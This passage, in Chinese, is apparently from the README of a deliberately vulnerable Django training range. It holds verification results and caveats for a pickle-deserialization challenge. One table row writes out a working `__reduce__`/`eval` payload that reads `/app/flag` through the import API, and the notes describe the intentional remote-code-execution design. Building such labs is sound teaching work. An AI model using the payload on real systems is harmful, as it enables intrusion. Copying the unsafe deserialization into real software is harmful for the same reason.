| 真实漏洞利用 | ✅ `__reduce__` 返回 `(eval, ("open('/app/flag', encoding='utf-8').read()",))`，恶意 pickle Base64（108 个字符）提交 `POST /api/preferences/import` → HTTP 200，`resultType=str`，`result` 为运行时 flag 字符串，`applied=false`；随后 `/verify` 返回 `{"passed":true}` |
| 利用后正常流程 | ✅ 利用后 `/healthz` 仍 200，重复正常导出/导入仍还原默认偏好 |
| 自动化冒烟测试 | ✅ **23/23 通过，退出码 0**；最终输出 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt) |
| 重启验证 | ✅ 修复了首次测试中发现的“只读 `/app/flag` 直接覆盖失败”问题后，`docker compose -p cns-deserialize restart` → `healthy`，再次运行冒烟 **23/23 通过** |
| 自定义 FLAG 隔离 | ✅ 独立实例 B（项目 `cns-deserialize-flagcheck`，端口 `18016`，`FLAG=flag{custom_deserialize_instance_b_7e4c1a}`）冒烟 **23/23**；实例 B 接受自定义值、拒绝开发默认值；主实例 A 拒绝 B 的自定义值；B 重启后仍保持自定义值；验证后已删除 B 项目 |
| 页面内联 JS | ✅ 用 Node v24.21.0 `--check` 做语法检查，退出码 0；未在本阶段进行真实浏览器交互/截图 |
| 截图 | ✅ [`docs/evidence/01-workbench-preferences.png`](docs/evidence/01-workbench-preferences.png)（Edge 无头浏览器实际渲染） |

---

## 十、边界说明与注意事项

1. **仅教学使用**：应用故意允许任意 pickle 代码执行（RCE），不要把实例暴露到公网、校园网公共网段或生产环境；建议只在调度器分配的内网隔离网络中使用。任何能访问首页的人都可以发起攻击。
2. **flag 生命周期**：生产实例由调度器通过 `FLAG` 注入唯一值；compose 未传时默认值与 `flag.txt` 一致（`flag{dev_deserialize_python_django_2026}`），entrypoint 也支持回退到镜像内 `flag.txt`。entrypoint 以原子写入方式生成 `/app/flag`（400），删除 `/app/flag.txt`，并从 Gunicorn 进程环境移除 `FLAG`。同一容器 `restart` 会复用当前环境里的 `FLAG` 重新写入；**重建容器（down 后 up）才会重新读取新的 `FLAG`**。应用不挂载卷，偏好不保存到服务端；平台通关状态由平台保存。
3. **不要用其他漏洞替代 pickle**：导入接口的凭据/会话模型为空（无 Cookie、无会话），`csrf_exempt` 只是为了让无状态 JSON API 易被脚本调用，不构成通关链；唯一通关链是对不可信 pickle 的反序列化。`/verify` 的恒定时间比较只是校验实现细节，不修复 RCE。
4. **漏洞范围**：`normalize_export_preferences` 只保护导出生成，不保护导入；`/api/preferences/import` 的错误返回不会回显异常细节，但这只是防御性改进，不能阻止合法 pickle 中的 `__reduce__` 执行。修复时要整体替换格式（见第八节）。
5. **没有数据库/会话/静态目录**：`DATABASES = {}`、无 `django.contrib.auth`/`sessions`/`staticfiles`；偏好由浏览器 localStorage 保存，服务端仅在导出/导入时转换。页面上的“显示侧边导航”等偏好是迁移的业务数据，当前设置页仅直接反映主题、密度和显示名称，其余项供导出/导入和主工作区使用。
6. **单 worker 与 DoS**：Gunicorn 只用 1 个 sync worker 以控制 512m 内的内存；恶意 pickle 如果执行阻塞/退出类代码（例如死循环、`os._exit`）会影响该实例的可用性，这是 RCE 的固有风险。`/verify` 的 30 分钟超时与平台回收由调度器负责；本场景不提供抗 DoS 保证。
7. **构建环境**：镜像构建需要拉取 `python:3.12-slim-bookworm` 并通过 pip 从 PyPI 安装锁定版本依赖；离线构建需预热基础镜像与 wheel 缓存/私有源。已锁定依赖：Django 5.2.20、gunicorn 27.0.1、asgiref 3.14.0、sqlparse 0.6.1、packaging 26.4。
8. **调度端口/名称**：容器端口 8000；宿主端口由 `HOST_PORT` 控制（默认 8000）；不固定 `container_name`，请用 `-p <project>` 隔离。本次验证使用 `HOST_PORT=18006`、项目 `cns-deserialize`、镜像 `cns-range/deserialize-python-django:latest`。镜像 ID/大小可能随重新构建而变化，以实际构建为准。
9. **路径约定**：API 路径不带尾斜杠（`/api/preferences/import`、`/verify` 等）；请求体使用 `application/json`。`/verify` 比较前会去除候选值与期望值首尾空白；错误/缺失/空值为 `passed:false`。`/healthz` 仅表示 Gunicorn/Django 可响应，不代表 flag 可读；flag 文件缺失时 `/verify` 返回 503。
10. **截图与文档**：首页由 Edge 无头浏览器实际渲染并留存截图；浏览器内的表单交互未做自动化录制，交互链路由真实 HTTP 请求验证。
